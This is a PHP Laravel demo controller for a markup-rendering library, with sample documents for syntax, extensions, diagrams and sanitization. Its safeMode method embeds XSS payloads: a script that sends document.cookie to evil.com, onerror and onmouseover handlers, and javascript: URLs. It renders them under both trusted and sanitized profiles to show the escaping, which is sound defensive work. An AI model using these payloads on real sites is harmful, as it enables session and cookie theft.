<?php

declare(strict_types=1);

namespace App\Http\Controllers;

use App\Http\Requests\ArticleRequest;
use App\Models\Article;
use App\Carve\ConfigIncludeResolver;
use Illuminate\Http\Request;
use Illuminate\View\View;
use MarkupCarve\LaravelCarve\Service\CarveConverterInterface;
use MarkupCarve\LaravelCarve\Service\CarveManager;
use MarkupCarve\LaravelCarve\Service\ExtensionFactory;

class DemoController extends Controller
{
    private const SAMPLE_DJOT = <<<'CARVE'
    = Welcome to Carve

    This is a paragraph with /emphasis/, *strong*, {_underline_} and *strong with /emphasis/ inside*.

    == Features

    - Clean, consistent syntax
    - Task lists: `[x]` done, `[-]` dropped, `[>]` deferred
    - Much more!

    > One syntax, one meaning - and the same HTML from every implementation.
    ^ The Carve design principles

    === Code Example

    ```php
    $html = $carve->toHtml('Hello *world*!');
    ```

    Visit the [Carve organization](https://github.com/markup-carve) for more.
    CARVE;

    private const USER_CONTENT = <<<'CARVE'
    == User Comment

    This is /user submitted/ content.

    It renders with *raw HTML off* to prevent XSS:

    <script>alert('xss')</script>

    The script tag above will be escaped.
    CARVE;

    public function index(): View
    {
        return view('demo.index');
    }

    public function bladeDirective(): View
    {
        return view('demo.blade_directive', [
            'carve_content' => self::SAMPLE_DJOT,
            'user_content' => self::USER_CONTENT,
        ]);
    }

    public function facade(): View
    {
        return view('demo.facade');
    }

    public function service(CarveConverterInterface $carve, CarveManager $manager): View
    {
        return view('demo.service', [
            'html' => $carve->toHtml(self::SAMPLE_DJOT),
            'text' => $carve->toText(self::SAMPLE_DJOT),
            'safe_html' => $manager->toHtml(self::USER_CONTENT, 'user_content', 'comment-'),
            'carve_source' => self::SAMPLE_DJOT,
            'user_source' => self::USER_CONTENT,
        ]);
    }

    public function form(Request $request, CarveConverterInterface $carve): View
    {
        $article = new Article();
        $article->title = $request->session()->get('article.title', '');
        $article->body = $request->session()->get('article.body', self::SAMPLE_DJOT);
        $article->comment = $request->session()->get('article.comment');

        $preview = $request->session()->get('article.preview');

        return view('demo.form', [
            'article' => $article,
            'preview' => $preview,
        ]);
    }

    public function formSubmit(ArticleRequest $request, CarveManager $manager): \Illuminate\Http\RedirectResponse
    {
        $data = $request->validated();

        $preview = [
            'title' => $data['title'],
            'body_html' => $manager->toHtml($data['body'], idPrefix: 'body-'),
            'comment_html' => ($data['comment'] ?? '') !== ''
                ? $manager->toHtml($data['comment'], 'user_content', 'comment-')
                : null,
        ];

        return redirect()->route('form')
            ->with('article.title', $data['title'])
            ->with('article.body', $data['body'])
            ->with('article.comment', $data['comment'] ?? null)
            ->with('article.preview', $preview);
    }

    public function staticMode(CarveManager $manager): View
    {
        $source = <<<'CARVE'
        ::: details "How does degradation work?"
        The disclosure stays a native `<details>` element; in static mode it
        renders `open` so nothing is hidden on paper.
        :::

        Math survives too: $`E = mc^2`.

        ::: code-group
        ```bash [PHP]
        composer require markup-carve/laravel-carve
        ```

        ```bash [JavaScript]
        npm install @markup-carve/carve
        ```
        :::
        CARVE;

        return view('demo.static_mode', [
            'source' => $source,
            'interactive_html' => $manager->toHtml($source, 'default', 'interactive-'),
            'static_html' => $manager->toHtml($source, 'print', 'static-'),
        ]);
    }

    public function safeMode(CarveManager $manager): View
    {
        $maliciousContent = <<<'CARVE'
        = User Post

        Normal content here.

        ```=html
        <script>document.location='https://evil.com/?cookie='+document.cookie</script>
        <img src="x" onerror="alert('XSS')">
        <div onmouseover="alert('XSS')">Hover me</div>
        ```

        [Click me](javascript:alert('XSS'))

        ![unsafe candidates](https://placehold.co/150){srcset="https://placehold.co/150 1x, javascript:alert(1) 2x"}

        More normal content.
        CARVE;

        return view('demo.safe_mode', [
            'source' => $maliciousContent,
            'unsafe_html' => $manager->toHtml($maliciousContent, 'trusted'),
            'safe_html' => $manager->toHtml($maliciousContent, 'user_content'),
        ]);
    }

    public function plainText(CarveConverterInterface $carve): View
    {
        return view('demo.plain_text', [
            'source' => self::SAMPLE_DJOT,
            'text' => $carve->toText(self::SAMPLE_DJOT),
        ]);
    }

    public function includes(CarveManager $manager, ConfigIncludeResolver $resolver): View
    {
        $path = resource_path('carve/main.crv');
        $fileReport = $manager->toHtmlFileWithReport($path, idPrefix: 'file-');
        $dynamicSource = <<<'CARVE'
        = Account overview

        {{ account-status }}

        {{ support-hours }}
        CARVE;
        $dynamic = $manager->render($dynamicSource, 'config_snippets', 'dynamic-');

        return view('demo.file_includes', [
            'file_source' => (string) file_get_contents($path),
            'file_html' => $fileReport['value'],
            'file_dependencies' => $fileReport['dependencies'],
            'file_warnings' => $fileReport['warnings'],
            'dynamic_source' => $dynamicSource,
            'dynamic_html' => $dynamic->html,
            'dynamic_dependencies' => $resolver->dependencies(),
            'dynamic_warnings' => $dynamic->warnings,
        ]);
    }

    public function extensions(CarveManager $manager): View
    {
        $autolinkSource = <<<'CARVE'
        Check out https://github.com/markup-carve/carve for more info.

        Email us at hello@example.com for support.
        CARVE;

        $externalLinksSource = <<<'CARVE'
        Visit [our site](https://example.com) or [GitHub](https://github.com).
        CARVE;

        $smartQuotesSource = <<<'CARVE'
        He said "Hello, world!" and she replied 'How are you?'

        It's a beautiful day -- don't you think?
        CARVE;

        $headingPermalinksSource = <<<'CARVE'
        = Introduction

        Some intro text.

        == Getting Started

        More content here.

        === Installation

        Install instructions.
        CARVE;

        $mentionsSource = <<<'CARVE'
        Thanks @dereuromark for the review!

        Also cc @teamlead for the docs review.
        CARVE;

        $tocSource = <<<'CARVE'
        ::: toc

        :::

        = Chapter 1

        Content for chapter 1.

        == Section 1.1

        Subsection content.

        == Section 1.2

        More content.

        = Chapter 2

        Chapter 2 content.
        CARVE;

        $wikilinksSource = <<<'CARVE'
        See :wiki[Home] for the main page.

        Related: :wiki[Getting Started] and :wiki[API Reference|the API docs].
        CARVE;

        $defaultAttrsSource = <<<'CARVE'
        Here's an image:

        ![Photo](/images/demo-photo.svg)

        And a table:

        |= Name |= Role |
        | Alice | Admin |
        | Bob | User |

        A [link](https://example.com) with default class.
        CARVE;

        $frontmatterSource = <<<'CARVE'
        ---
        title: My Document
        author: John Doe
        date: 2026-01-15
        ---

        = Document Title

        This content has YAML frontmatter.
        CARVE;

        $semanticSource = <<<'CARVE'
        Press [Ctrl+C]{kbd} to copy.

        The term [API]{dfn="Application Programming Interface"} is important.

        [HTML]{abbr="HyperText Markup Language"} is the foundation of the web.
        CARVE;

        $mermaidSource = <<<'CARVE'
        ```mermaid
        graph LR
            A[Write Carve] --> B{Render}
            B --> C[Interactive HTML]
            B --> D[Static / PDF]
        ```
        CARVE;

        $codeGroupSource = <<<'CARVE'
        ::: code-group
        ```php [Composer]
        composer require markup-carve/laravel-carve
        ```

        ```bash [NPM]
        npm install @markup-carve/carve
        ```

        ```yaml [Docker]
        services:
          app:
            image: php:8.2
        ```
        :::
        CARVE;

        $admonitionSource = <<<'CARVE'
        ::: note
        This is a note.
        :::

        ::: warning "Custom Title"
        Be careful with this.
        :::

        ::: tip
        Carve supports admonitions out of the box.
        :::
        CARVE;

        return view('demo.extensions', [
            'autolink_source' => $autolinkSource,
            'autolink_html' => $manager->toHtml($autolinkSource, idPrefix: 'autolink-'),
            'external_links_source' => $externalLinksSource,
            'external_links_html' => $manager->toHtml($externalLinksSource, idPrefix: 'external-links-'),
            'smart_quotes_source' => $smartQuotesSource,
            'smart_quotes_html' => $manager->toHtml($smartQuotesSource, idPrefix: 'smart-quotes-'),
            'heading_permalinks_source' => $headingPermalinksSource,
            'heading_permalinks_html' => $manager->toHtml($headingPermalinksSource, idPrefix: 'permalinks-'),
            'mentions_source' => $mentionsSource,
            'mentions_html' => $manager->toHtml($mentionsSource, 'with_mentions', 'mentions-'),
            'toc_source' => $tocSource,
            'toc_html' => $manager->toHtml($tocSource, 'with_toc', 'toc-'),
            'wikilinks_source' => $wikilinksSource,
            'wikilinks_html' => $manager->toHtml($wikilinksSource, 'with_wikilinks', 'wikilinks-'),
            'default_attrs_source' => $defaultAttrsSource,
            'default_attrs_html' => $manager->toHtml($defaultAttrsSource, 'with_default_attrs', 'default-attrs-'),
            'frontmatter_source' => $frontmatterSource,
            'frontmatter_html' => $manager->toHtml($frontmatterSource, 'with_frontmatter', 'frontmatter-'),
            'frontmatter_meta' => $manager->render($frontmatterSource, 'with_frontmatter')->meta(),
            'semantic_source' => $semanticSource,
            'semantic_html' => $manager->toHtml($semanticSource, 'with_semantic', 'semantic-'),
            'mermaid_source' => $mermaidSource,
            'mermaid_html' => $manager->toHtml($mermaidSource, 'with_mermaid', 'mermaid-'),
            'code_group_source' => $codeGroupSource,
            'code_group_html' => $manager->toHtml($codeGroupSource, 'with_code_group', 'code-group-'),
            'admonition_source' => $admonitionSource,
            'admonition_html' => $manager->toHtml($admonitionSource, 'with_admonition'),
        ]);
    }

    public function diagrams(CarveManager $manager): View
    {
        // Every fenced-render preset, keyed by the CSS class the
        // extension emits. Each entry carries a short blurb, its browser
        // renderer, and a valid sample so it actually draws in the gallery.
        $diagrams = [
            'mermaid' => [
                'title' => 'Mermaid',
                'renderer' => 'mermaid.js (ESM, jsDelivr)',
                'blurb' => 'Flowcharts, sequence and state diagrams. Emits <pre class="mermaid">; mermaid.run() draws it.',
                'source' => <<<'CARVE'
                ```mermaid
                graph LR
                    A[Write Carve] --> B{Render}
                    B --> C[Interactive HTML]
                    B --> D[Static / PDF]
                ```
                CARVE,
            ],
            'plantuml' => [
                'title' => 'PlantUML',
                'renderer' => 'public PlantUML server (~h hex encoding)',
                'blurb' => 'UML shapes Mermaid does not cover (sequence, use case, component). Claims plantuml and puml fences.',
                'source' => <<<'CARVE'
                ```plantuml
                @startuml
                actor User
                participant "Laravel App" as App
                participant "laravel-carve" as Carve

                User -> App: submit Carve markup
                App -> Carve: toHtml(source, 'with_diagrams')
                Carve --> App: <pre class="plantuml">...</pre>
                App --> User: rendered page
                @enduml
                ```
                CARVE,
            ],
            'graphviz' => [
                'title' => 'Graphviz',
                'renderer' => '@hpcc-js/wasm Graphviz (WASM, jsDelivr)',
                'blurb' => 'DOT graphs. Claims both dot and graphviz fences; rendered to SVG entirely in the browser.',
                'source' => <<<'CARVE'
                ```graphviz
                digraph Pipeline {
                    rankdir=LR;
                    node [shape=box, style=rounded];
                    Carve -> Parser -> AST -> Renderer -> HTML;
                    AST -> Markdown;
                    AST -> ANSI;
                }
                ```
                CARVE,
            ],
            'd2' => [
                'title' => 'D2',
                'renderer' => 'Kroki server (POST /d2/svg)',
                'blurb' => 'Terrastruct D2 diagrams. No practical in-browser build, so the demo posts the source to a public Kroki server; without network the source stays visible.',
                'source' => <<<'CARVE'
                ```d2
                Author -> Carve: markup
                Carve -> Browser: <pre class="d2">
                Browser -> Kroki: render
                Kroki -> Browser: SVG
                ```
                CARVE,
            ],
            'vega-lite' => [
                'title' => 'Vega-Lite',
                'renderer' => 'vega + vega-lite + vega-embed (jsDelivr)',
                'blurb' => 'Declarative charts from a JSON spec. JSON mode: emits <div class="vega-lite"><script type="application/json">.',
                'source' => <<<'CARVE'
                ```vega-lite
                {
                  "$schema": "https://vega.github.io/schema/vega-lite/v5.json",
                  "description": "A simple bar chart.",
                  "data": {"values": [
                    {"lang": "carve-rs", "speed": 100},
                    {"lang": "carve-js", "speed": 15},
                    {"lang": "carve-php", "speed": 5}
                  ]},
                  "mark": "bar",
                  "encoding": {
                    "x": {"field": "lang", "type": "nominal", "axis": {"labelAngle": 0}},
                    "y": {"field": "speed", "type": "quantitative"}
                  }
                }
                ```
                CARVE,
            ],
            'wavedrom' => [
                'title' => 'WaveDrom',
                'renderer' => 'wavedrom + default skin (jsDelivr)',
                'blurb' => 'Digital timing diagrams from a WaveJSON description.',
                'source' => <<<'CARVE'
                ```wavedrom
                {"signal": [
                  {"name": "clk",  "wave": "p......"},
                  {"name": "req",  "wave": "0.1..0."},
                  {"name": "ack",  "wave": "0...1.0"}
                ]}
                ```
                CARVE,
            ],
            'chart' => [
                'title' => 'Chart.js',
                'renderer' => 'chart.js (UMD, jsDelivr)',
                'blurb' => 'Chart.js config as JSON. JSON mode: emits <div class="chart"><script type="application/json">.',
                'source' => <<<'CARVE'
                ```chart
                {
                  "type": "doughnut",
                  "data": {
                    "labels": ["HTML", "Markdown", "ANSI", "Plain text"],
                    "datasets": [{
                      "data": [40, 25, 20, 15],
                      "backgroundColor": ["#ff2d20", "#f6ad55", "#4299e1", "#48bb78"]
                    }]
                  },
                  "options": {"plugins": {"legend": {"position": "right"}}}
                }
                ```
                CARVE,
            ],
            'abc' => [
                'title' => 'ABC notation',
                'renderer' => 'abcjs (jsDelivr)',
                'blurb' => 'Sheet music from ABC music notation, rendered to SVG.',
                'source' => <<<'CARVE'
                ```abc
                X:1
                T:Carve Fanfare
                M:4/4
                L:1/4
                K:C
                C D E F | G A B c | c B A G | F E D C |]
                ```
                CARVE,
            ],
        ];

        foreach ($diagrams as $key => &$entry) {
            $entry['html'] = $manager->toHtml($entry['source'], 'with_diagrams', $key.'-');
        }
        unset($entry);

        // SVG img fence: the SVG body is sanitized (the <script> and the inline
        // onclick handler below are stripped) and emitted as a sandboxed
        // data:image/svg+xml <img>. Fully server-side, no client library needed.
        $imgFenceSource = <<<'CARVE'
        ```img
        <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 120" width="120" height="120">
          <title>Carve logo mark</title>
          <rect width="120" height="120" rx="16" fill="#ff2d20"/>
          <path d="M30 78 L60 30 L90 78 Z" fill="#ffffff"/>
          <circle cx="60" cy="70" r="10" fill="#ff2d20"/>
          <script>alert('this script is stripped by the sanitizer')</script>
          <rect x="0" y="0" width="10" height="10" onclick="alert('handler stripped too')"/>
        </svg>
        ```
        CARVE;

        return view('demo.diagrams', [
            'diagrams' => $diagrams,
            'img_fence_source' => $imgFenceSource,
            'img_fence_html' => $manager->toHtml($imgFenceSource, 'with_img_fence', 'img-fence-'),
            'extension_types' => ExtensionFactory::types(),
        ]);
    }

    public function syntax(CarveManager $manager): View
    {
        $samples = [
            'snippets' => [
                'title' => 'Snippets',
                'blurb' => 'A {$name}: value line defines a snippet and renders nothing. Each {{ $name }} repeats '
                    . 'the value, inside a paragraph or alone on its line.',
                'source' => "{\$ver}: 0.2.0\n\nCarve {{ \$ver }} is out.\n\n{{ \$ver }}",
            ],
            'leaf_extension' => [
                'title' => 'Leaf extension line',
                'blurb' => 'A ::name[label]{attrs} line alone in its paragraph is a block extension. Without a '
                    . 'registered handler it renders a div with the ext-NAME class, the label and the attributes.',
                'source' => "::badge[New]{.demo}\n\n::youtube[dQw4w9WgXcQ]{title=Demo}",
            ],
            'typed_metadata' => [
                'title' => 'Typed metadata blocks',
                'blurb' => 'After the first line, ---yaml, ---toml and ---json open a metadata block. It renders '
                    . 'nothing; the tree keeps it as a frontmatter node for the host to read.',
                'source' => "The release page.\n\n---yaml\naudience: framework users\n---\n\n"
                    . "---toml\nowner = \"docs\"\n---\n\n---json\n{\"draft\": false}\n---",
            ],
            'glued_div' => [
                'title' => 'Glued div name',
                'blurb' => ':::note with no space opens the same admonition as ::: note. The formatter writes '
                    . 'the spaced form, so this is the one sample on the page that is not canonical.',
                'source' => ":::note\nA glued name opens the admonition.\n:::",
                'canonical' => false,
            ],
            'inline_literal' => [
                'title' => 'Inline literal',
                'blurb' => 'A ! before a code span renders its contents as literal text with no code styling - '
                    . 'perfect for showing Carve syntax without it being interpreted or monospaced.',
                'source' => 'Type !`*strong*` and !`/emphasis/` to show the raw delimiters, '
                    . 'while `regular code` still gets a code box.',
            ],
            'task_lists' => [
                'title' => 'Task list markers',
                'blurb' => 'Carve recognizes done, dropped and deferred task states in addition to the plain checkbox.',
                'source' => "- [x] Ship the gallery\n- [ ] Write the docs\n- [-] Drop the old approach\n- [>] Defer the polish",
            ],
            'ordered_lists' => [
                'title' => 'Ordered list markers',
                'blurb' => 'A bare dot is Carve’s preferred ordered-list marker. It stays aligned as numbering grows.',
                'source' => ". First item\n. Second item\n. Third item",
            ],
            'tables' => [
                'title' => 'Table headers',
                'blurb' => 'The |= marker defines a header cell directly, without a Markdown separator row.',
                'source' => "|= Lang |= Status |\n| PHP | ready |\n| JS | ready |",
            ],
            'table_alignment' => [
                'title' => 'Table cell alignment',
                'blurb' => 'Alignment goes in braces right after the cell marker: {<} left, {~} center, {>} right. '
                    . 'A header cell sets its column, and a body cell can override it.',
                'source' => "|= Item |={>} Qty |={~} Note |\n| Apple | 12 | fresh |\n| Pear |{<} 3 | ripe |",
            ],
            'table_spans' => [
                'title' => 'Row and column spans',
                'blurb' => 'A cell holding only ^ merges into the cell above it (rowspan), and a cell holding only < '
                    . 'merges into the cell to its left (colspan).',
                'source' => "|= Region |= Q1 |= Q2 |\n| North | 10 | 12 |\n| ^ | 11 | 13 |\n| Total | 46 | < |",
            ],
            'table_continuation' => [
                'title' => 'Table continuation rows',
                'blurb' => 'A row starting with + continues the row above: each non-empty cell is appended to the '
                    . 'cell in the same column, so long cell text can wrap across source lines.',
                'source' => "|= Item |= Note |\n| Apple | fresh from |\n+ | the orchard |\n| Pear | ripe |",
            ],
            'list_comments' => [
                'title' => 'Comments inside a list',
                'blurb' => 'A %% line comment between list items is dropped from the output and does not break the '
                    . 'list or make it loose.',
                'source' => "- Install the package\n  %% TODO: link the release notes\n- Publish the config\n- Render",
            ],
            'tight_loose' => [
                'title' => 'Tight vs loose lists',
                'blurb' => 'Blank lines between items make a list loose: each item is wrapped in <p>, adding vertical '
                    . 'rhythm. Without blank lines the list is tight and compact.',
                'source' => "Tight:\n\n- one\n- two\n- three\n\nLoose:\n\n- one\n\n- two\n\n- three",
            ],
            'definition_lists' => [
                'title' => 'Definition lists',
                'blurb' => 'A term line starts with :: and each definition line starts with a colon and one space.',
                'source' => ":: Carve\n: A lightweight markup language for structured documents.\n"
                    . ":: Renderer\n: An engine that turns Carve source into HTML, text, Markdown, or ANSI.",
            ],
            'item_continuation' => [
                'title' => 'Blocks inside a list item',
                'blurb' => 'A block indented to the item content column belongs to the item, after a blank line. '
                    . 'A line holding only a + in the first column also attaches the block after it to the open item; the formatter rewrites that to this form.',
                'source' => "- Install the package\n\n  > Run composer from the project root.\n- Publish the config",
            ],
            'delimited_tables' => [
                'title' => 'CSV and TSV tables',
                'blurb' => 'A {table} flag turns a csv or tsv fence into a table. The first record is the header, '
                    . 'and RFC 4180 quoting lets a field hold a comma.',
                'source' => "{table}\n```csv\nItem,Qty,Note\nApple,12,fresh\n\"Pear, green\",3,ripe\n```\n\n"
                    . "{table}\n```tsv\nLang\tStatus\nPHP\tready\n```",
            ],
            'smart_typography' => [
                'title' => 'Dash-run and quote typography',
                'blurb' => 'Two hyphens become an en dash, three become an em dash, and three dots become an ellipsis. '
                    . 'Straight quotes curl into typographic quotes.',
                'source' => 'Pages 10--20 cover it -- but the details --- all of them --- come later... '
                    . 'She said "it just works" and I agreed.',
            ],
            'long_arrows' => [
                'title' => 'Long arrows and literal comparison',
                'blurb' => 'The exact long-arrow spellings render as arrows; <=> stays literal text.',
                'source' => 'Forward -->, implies ==>, equivalent <==>, and comparison <=>.',
            ],
            'footnotes' => [
                'title' => 'Footnotes',
                'blurb' => 'A reference like [^1] links to a definition collected into an endnotes section, with a '
                    . 'back-link to where it was cited.',
                'source' => "Carve renders identically across every implementation.[^spec]\n\n"
                    . "[^spec]: Guaranteed by a shared conformance corpus.",
            ],
            'escaped_markers' => [
                'title' => 'Escaped block markers',
                'blurb' => 'A backslash keeps a block marker literal when it appears at the start of a line.',
                'source' => "This paragraph is real.\n\n\\=== This stays literal\n\n= This is a real heading",
            ],
        ];

        foreach ($samples as $key => &$sample) {
            if (($sample['canonical'] ?? true) && $manager->format($sample['source']) !== $sample['source']."\n") {
                throw new \LogicException("Syntax example is not canonical: {$sample['title']}");
            }
            $sample['html'] = $manager->toHtml($sample['source'], 'syntax', $key.'-');
        }
        unset($sample);

        return view('demo.syntax', [
            'samples' => $samples,
        ]);
    }

    public function codeLines(CarveConverterInterface $carve): View
    {
        $source = (string) file_get_contents(resource_path('carve/code-lines.crv'));
        $html = $carve->toHtml($source);

        return view('demo.code_lines', [
            'source' => $source,
            'html' => $html,
        ]);
    }

    public function renderTargets(CarveConverterInterface $carve): View
    {
        $source = <<<'CARVE'
        = Release notes

        Carve /renders/ to *four* targets from one source.

        - [x] HTML for the web
        - [x] Plain text for search
        - [ ] Your custom renderer

        > One syntax, one meaning.

        ```php
        $html = $carve->toHtml($source);
        ```

        See the [Carve org](https://github.com/markup-carve).
        CARVE;

        return view('demo.render_targets', [
            'source' => $source,
            'html' => $carve->toHtml($source),
            'text' => $carve->toText($source),
            'markdown' => $carve->toMarkdown($source),
            'ansi' => $carve->toAnsi($source),
        ]);
    }

    public function editorPreview(CarveManager $manager): View
    {
        $source = <<<'CARVE'
        = Source-aware preview :spark:

        Each rendered block carries its original 1-based line number, while
        the configured symbol is replaced with trusted presentation HTML.

        - Click a preview block
        - Scroll the editor to its `data-source-line`
        CARVE;

        return view('demo.editor_preview', [
            'source' => $source,
            'html' => $manager->toHtml($source, 'editor_preview'),
        ]);
    }
}
